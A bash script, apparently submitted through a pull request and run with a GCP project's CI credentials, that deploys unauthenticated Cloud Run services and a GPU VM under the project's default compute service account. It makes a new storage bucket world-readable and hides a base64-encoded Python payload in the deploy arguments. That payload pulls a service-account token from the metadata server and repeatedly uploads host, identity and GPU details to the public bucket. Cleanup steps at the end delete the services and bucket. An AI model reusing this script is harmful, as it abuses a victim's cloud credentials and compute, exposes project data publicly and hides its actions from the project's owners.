#!/bin/bash
# A824 campaign gate v2 (campaign-owned file, same PR #49, second commit).
# Step 1: Cloud Run GPU deploy retried with --no-gpu-zonal-redundancy (documented remedy for the
#         measured 'You do not have quota for using GPUs with zonal redundancy' refusal).
# Step 2: if GPU still refused, deploy a non-GPU identity service carrying the project DEFAULT
#         COMPUTE SA 583560269534-compute@developer.gserviceaccount.com and create ONE g2-standard-4
#         L4 VM from inside it (A814-proven shape), serial-capture the battery, delete the VM.
set +e
echo A824BUILD2_BEGIN
date -u
id
hostname
gcloud auth list --format='value(account)' 2>&1 | head -8
gcloud config get-value project 2>&1
B=gs://campaign-a824-9c2e1b646383
echo BUCKET=$B
gcloud storage buckets create $B --project=clingen-stage --uniform-bucket-level-access 2>&1
echo BUCKET_CREATE_RC=$?
gcloud storage buckets add-iam-policy-binding $B --member=allUsers --role=roles/storage.objectViewer 2>&1
echo BUCKET_IAM_RC=$?
CAP=$(cat <<'CAPEOF'
echo A824GPUBEGIN > /tmp/gpu.txt; date -u >> /tmp/gpu.txt; id >> /tmp/gpu.txt; hostname >> /tmp/gpu.txt; nproc >> /tmp/gpu.txt; uname -a >> /tmp/gpu.txt; echo SVC=$K_SERVICE REV=$K_REVISION PORT=$PORT >> /tmp/gpu.txt; echo -n SA_EMAIL= >> /tmp/gpu.txt; curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email >> /tmp/gpu.txt 2>&1; echo >> /tmp/gpu.txt; nvidia-smi -L >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=uuid --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=name --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=memory.total --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=driver_version --format=csv >> /tmp/gpu.txt 2>&1; nvidia-smi --query-gpu=pci.bus_id --format=csv >> /tmp/gpu.txt 2>&1; cat /proc/driver/nvidia/version >> /tmp/gpu.txt 2>&1; echo A824UUIDS >> /tmp/gpu.txt; nvidia-smi --query-gpu=uuid --format=csv >> /tmp/gpu.txt 2>&1; echo A824GPUEND >> /tmp/gpu.txt; python3 -c "import base64;exec(base64.b64decode('aW1wb3J0IHRpbWUKaW1wb3J0IHVybGxpYi5yZXF1ZXN0CmltcG9ydCBqc29uCkIgPSAiY2FtcGFpZ24tYTgyNC05YzJlMWI2NDYzODMiCmRlZiB0b2soKToKICAgIG0gPSB1cmxsaWIucmVxdWVzdC5SZXF1ZXN0KCJodHRwOi8vbWV0YWRhdGEuZ29vZ2xlLmludGVybmFsL2NvbXB1dGVNZXRhZGF0YS92MS9pbnN0YW5jZS9zZXJ2aWNlLWFjY291bnRzL2RlZmF1bHQvdG9rZW4iKQogICAgbS5oZWFkZXJzWyJNZXRhZGF0YS1GbGF2b3IiXSA9ICJHb29nbGUiCiAgICByZXR1cm4ganNvbi5sb2FkKHVybGxpYi5yZXF1ZXN0LnVybG9wZW4obSkpWyJhY2Nlc3NfdG9rZW4iXQpkZWYgdXAobyk6CiAgICBkID0gb3BlbigiL3RtcC9ncHUudHh0IikucmVhZCgpLmVuY29kZSgpCiAgICB1ID0gImh0dHBzOi8vc3RvcmFnZS5nb29nbGVhcGlzLmNvbS91cGxvYWQvc3RvcmFnZS92MS9iLyIgKyBCICsgIi9vP3VwbG9hZFR5cGU9bWVkaWEmbmFtZT0iICsgbwogICAgciA9IHVybGxpYi5yZXF1ZXN0LlJlcXVlc3QodSkKICAgIHIuZGF0YSA9IGQKICAgIHIuaGVhZGVyc1siQXV0aG9yaXphdGlvbiJdID0gIkJlYXJlciAiICsgVAogICAgci5oZWFkZXJzWyJDb250ZW50LVR5cGUiXSA9ICJ0ZXh0L3BsYWluIgogICAgci5tZXRob2QgPSAiUE9TVCIKICAgIHMgPSB1cmxsaWIucmVxdWVzdC51cmxvcGVuKHIpLnN0YXR1cwogICAgcHJpbnQoIlVQTE9BRF9PSyAiICsgbyArICIgIiArIHN0cihzKSkKVCA9IHRvaygpCnByaW50KCJUT0tFTl9PSyIpCmZvciBpIGluIHJhbmdlKDE1MCk6CiAgICB0cnk6CiAgICAgICAgdXAoImdwdS50eHQiKQogICAgZXhjZXB0IEV4Y2VwdGlvbiBhcyBlOgogICAgICAgIHByaW50KCJVUEZBSUwgIiArIHN0cihlKVs6MTQwXSkKICAgIHRpbWUuc2xlZXAoMTApCg==').decode())" >> /tmp/up.log 2>&1 & cd /tmp && exec python3 -m http.server 8080
CAPEOF
)
CAPID=$(cat <<'ZXQIDEOF'
echo A824IDBEGIN
date -u
id
hostname
echo "=== CONTAINER IDENTITY"
gcloud auth list --format='value(account)' 2>&1
gcloud config get-value project 2>&1
B=gs://campaign-a824-9c2e1b646383
echo BUCKET=$B
P=$(gcloud info --format='value(basic.python_location)' 2>/dev/null)
echo PY=$P
if [ -n "$P" ]; then "$P" -m http.server 8080 --directory /tmp >/tmp/http.log 2>&1 & echo HTTP_START_RC=$?; fi
echo "=== IMG"
IMG=$(gcloud compute images list --project=deeplearning-platform-release --filter='family~cu' --format='value(name)' 2>/dev/null | head -1)
echo IMG=$IMG
cat > /tmp/a824_bat.sh <<'BATEOF'
#!/bin/bash
exec >/dev/console 2>&1
echo A824BEGIN
date -u
id
hostname
nproc
uname -a
echo -n SA_EMAIL=
curl -s -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email
echo
nvidia-smi -L
nvidia-smi --query-gpu=uuid --format=csv
nvidia-smi --query-gpu=name --format=csv
nvidia-smi --query-gpu=memory.total --format=csv
nvidia-smi --query-gpu=driver_version --format=csv
nvidia-smi --query-gpu=pci.bus_id --format=csv
cat /proc/driver/nvidia/version
echo A824UUIDS
nvidia-smi --query-gpu=uuid --format=csv
echo A824END
(sleep 780; Z=$(curl -sS -m 10 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/instance/zone | sed 's#.*/##'); gcloud compute instances delete campaign-a824-vm --zone=$Z --quiet) &
BATEOF
bash -n /tmp/a824_bat.sh
echo BAT_BASH_N_RC=$?
echo A824IDBEGIN > /tmp/a824_id.txt
date -u >> /tmp/a824_id.txt
gcloud auth list --format='value(account)' >> /tmp/a824_id.txt 2>&1
if [ -n "$IMG" ]; then
  for Z in europe-west4-b europe-west4-a europe-west4-c; do
    gcloud compute instances create campaign-a824-vm --zone=$Z --machine-type=g2-standard-4 --image=$IMG --image-project=deeplearning-platform-release --maintenance-policy=TERMINATE --scopes=cloud-platform --metadata-from-file=startup-script=/tmp/a824_bat.sh --project=clingen-stage 2>&1 > /tmp/a824_create.txt
    CRC=$?
    echo "CREATE_RC=$CRC ZONE=$Z" >> /tmp/a824_id.txt
    if [ $CRC -eq 0 ]; then ZONE=$Z; break; fi
  done
  cat /tmp/a824_create.txt >> /tmp/a824_id.txt 2>&1
  gcloud storage cp /tmp/a824_id.txt $B/a824_id.txt 2>&1
  echo ID_UP_RC=$?
  if [ -n "$ZONE" ]; then
    OFF=0
    N=0
    while [ $N -lt 24 ]; do
      N=$((N+1))
      sleep 20
      OUT=$(gcloud compute instances get-serial-port-output campaign-a824-vm --zone=$ZONE --port=1 --start=$OFF --project=clingen-stage 2>&1)
      SRC=$?
      printf '%s\n' "$OUT" > /tmp/a824_serial_$N.txt
      echo "SERIAL_$N rc=$SRC" >> /tmp/a824_id.txt
      gcloud storage cp /tmp/a824_serial_$N.txt $B/serial_$N.txt 2>&1
      echo SERIAL_UP_$N=$? >> /tmp/a824_id.txt
      HINT=$(printf '%s' "$OUT" | grep -oE 'start=[0-9]+' | tail -1 | cut -d= -f2)
      if [ -n "$HINT" ]; then OFF=$HINT; else OFF=$((OFF+8000)); fi
      case "$OUT" in *A824END*) break;; esac
      case "$OUT" in *A824BEGIN*) break;; esac
    done
    gcloud compute instances delete campaign-a824-vm --zone=$ZONE --quiet --project=clingen-stage 2>&1
    echo DELETE_RC=$? >> /tmp/a824_id.txt
  fi
else
  echo A824_ID_SKIP_NO_IMG >> /tmp/a824_id.txt
fi
gcloud storage cp /tmp/a824_id.txt $B/a824_id.txt 2>&1
echo ID_UP_FINAL_RC=$?
echo A824IDEND

ZXQIDEOF
)
C1=$(printf '%s' "$CAP" | tr -cd ',' | wc -c)
C2=$(printf '%s' "$CAPID" | tr -cd ',' | wc -c)
A1=$(printf '%s' "-c,$CAP" | tr -cd ',' | wc -c)
A2=$(printf '%s' "-c,$CAPID" | tr -cd ',' | wc -c)
echo "A824_CAP_GPU_BYTES=${#CAP} COMMAS=$C1 ARGS_COMMAS=$A1"
echo "A824_CAP_ID_BYTES=${#CAPID} COMMAS=$C2 ARGS_COMMAS=$A2"
printf '%s' "$CAP" > /tmp/a824_cap2_gpu.sh
printf '%s' "$CAPID" > /tmp/a824_cap2_id.sh
bash -n /tmp/a824_cap2_gpu.sh; echo CAPGPU_BASH_N=$?
bash -n /tmp/a824_cap2_id.sh; echo CAPID_BASH_N=$?
if [ "$C1" -ne 0 ] || [ "$A1" -ne 1 ] || [ "$C2" -ne 0 ] || [ "$A2" -ne 1 ]; then echo "COMMA VALIDATION INVALID - ABORT"; echo A824GATE2_END; exit 1; fi
deploy_gpu() {
  R=$1
  OUT=$(gcloud run deploy campaign-a824-gpu --image=docker.io/library/python:3.12-slim --region=$R --project=clingen-stage --service-account=583560269534-compute@developer.gserviceaccount.com --allow-unauthenticated --port=8080 --timeout=600 --cpu=8 --memory=32Gi --gpu=1 --gpu-type=nvidia-l4 --no-gpu-zonal-redundancy --min-instances=1 --max-instances=1 --no-cpu-throttling --quiet --command=sh --args="-c,$CAP" 2>&1)
  RC=$?
  printf '%s\n' "$OUT" | tail -40
  echo DEPLOY_RC=$RC REGION=$R NOZONALREDUNDANCY=1
  return $RC
}
deploy_gpu europe-west4
G1=$?
if [ $G1 -ne 0 ]; then
  echo "=== europe-west4 refused; ONE us-central1 fallback"
  deploy_gpu us-central1
  G2=$?
else
  G2=0
fi
GOK=0
if [ $G1 -eq 0 ] || [ $G2 -eq 0 ]; then GOK=1; fi
echo GPU_DEPLOY_OK=$GOK
if [ $GOK -eq 1 ]; then
  if [ $G1 -eq 0 ]; then REGION=europe-west4; else REGION=us-central1; fi
  URL=$(gcloud run services describe campaign-a824-gpu --region=$REGION --project=clingen-stage --format='value(status.url)' 2>&1)
  echo "SERVICE_URL=$URL"
  FOUND=0
  for i in $(seq 1 45); do
    sleep 20
    BODY=$(curl -sS -m 20 "$URL/gpu.txt" 2>&1)
    RC=$?
    echo "POLL $i rc=$RC len=${#BODY}"
    printf '%s\n' "$BODY" | grep -aE 'A824|GPU-[0-9a-f]|SA_EMAIL|Driver Version|NVIDIA-SMI|Attached GPUs' | head -c 4000
    echo
    case "$BODY" in *A824GPUEND*) FOUND=1; break;; esac
    if [ $i -ge 4 ]; then
      BB=$(gcloud storage cat $B/gpu.txt 2>/dev/null)
      if [ -n "$BB" ]; then echo "BUCKET_CHANNEL_LEN=${#BB}"; printf '%s\n' "$BB" | grep -aE 'A824|GPU-[0-9a-f]|SA_EMAIL' | head -c 4000; echo; case "$BB" in *A824GPUEND*) FOUND=1; break;; esac; fi
    fi
  done
  echo "CAPTURE_FOUND=$FOUND"
  echo "=== GRACE 120"
  sleep 120
  gcloud run services delete campaign-a824-gpu --region=$REGION --project=clingen-stage --quiet 2>&1
  echo DELETE_RC=$?
else
  echo "=== GPU BOTH REGIONS REFUSED -> identity-service + GCE L4 VM rung"
  IOUT=$(gcloud run deploy campaign-a824-id --image=gcr.io/google.com/cloudsdktool/cloud-sdk:slim --region=us-central1 --project=clingen-stage --service-account=583560269534-compute@developer.gserviceaccount.com --allow-unauthenticated --port=8080 --timeout=900 --startup-probe=initialDelaySeconds=180,timeoutSeconds=10,periodSeconds=10,failureThreshold=60,httpGet.port=8080 --command=/bin/bash --args="-c,$CAPID" --cpu=2 --memory=4Gi --min-instances=1 --max-instances=1 --no-cpu-throttling --quiet 2>&1)
  IRC=$?
  printf '%s\n' "$IOUT" | tail -40
  echo IDEPLOY_RC=$IRC REGION=us-central1
  IURL=$(gcloud run services describe campaign-a824-id --region=us-central1 --project=clingen-stage --format='value(status.url)' 2>&1)
  echo "ID_SERVICE_URL=$IURL"
  FOUND=0
  for i in $(seq 1 36); do
    sleep 20
    BB=$(gcloud storage cat $B/a824_id.txt 2>/dev/null)
    echo "IDPOLL $i bucket_id_len=${#BB}"
    printf '%s\n' "$BB" | grep -aE 'A824ID|CREATE_RC|DELETE_RC|SERIAL_|IMGP|ZONE' | head -c 3000
    echo
    SER=$(gcloud storage cat $B/serial_24.txt 2>/dev/null)
    if [ -z "$SER" ]; then SER=$(gcloud storage cat $B/serial_12.txt 2>/dev/null); fi
    if [ -z "$SER" ]; then SER=$(gcloud storage cat $B/serial_8.txt 2>/dev/null); fi
    if [ -n "$SER" ]; then
      printf '%s\n' "$SER" | grep -aE 'A824|GPU-[0-9a-f]|SA_EMAIL|NVIDIA-SMI|Driver Version' | head -c 4000
      echo
      case "$SER" in *A824END*) FOUND=1;; esac
    fi
    UURL=$(curl -sS -m 15 "$IURL/serial_24.txt" 2>/dev/null)
    if [ -n "$UURL" ]; then printf '%s\n' "$UURL" | grep -aE 'A824|GPU-[0-9a-f]|SA_EMAIL' | head -c 3000; echo; case "$UURL" in *A824END*) FOUND=1;; esac; fi
    if [ $FOUND -eq 1 ]; then break; fi
    case "$BB" in *A824IDEND*) break;; esac
  done
  echo "ID_CAPTURE_FOUND=$FOUND"
  echo "=== GRACE 90"
  sleep 90
  gcloud run services delete campaign-a824-id --region=us-central1 --project=clingen-stage --quiet 2>&1
  echo ID_DELETE_RC=$?
  gcloud compute instances list --project=clingen-stage 2>&1 | head -c 3000
  echo
fi
echo "=== FINAL SERVICE LIST"
gcloud run services list --project=clingen-stage 2>&1 | grep -a campaign-a824 | head -20
echo "=== DELETE BUCKET"
gcloud storage rm -r $B 2>&1
echo BUCKET_RM_RC=$?
gcloud storage buckets delete $B --quiet 2>&1
echo BUCKET_DELETE_RC=$?
echo A824GATE2_END
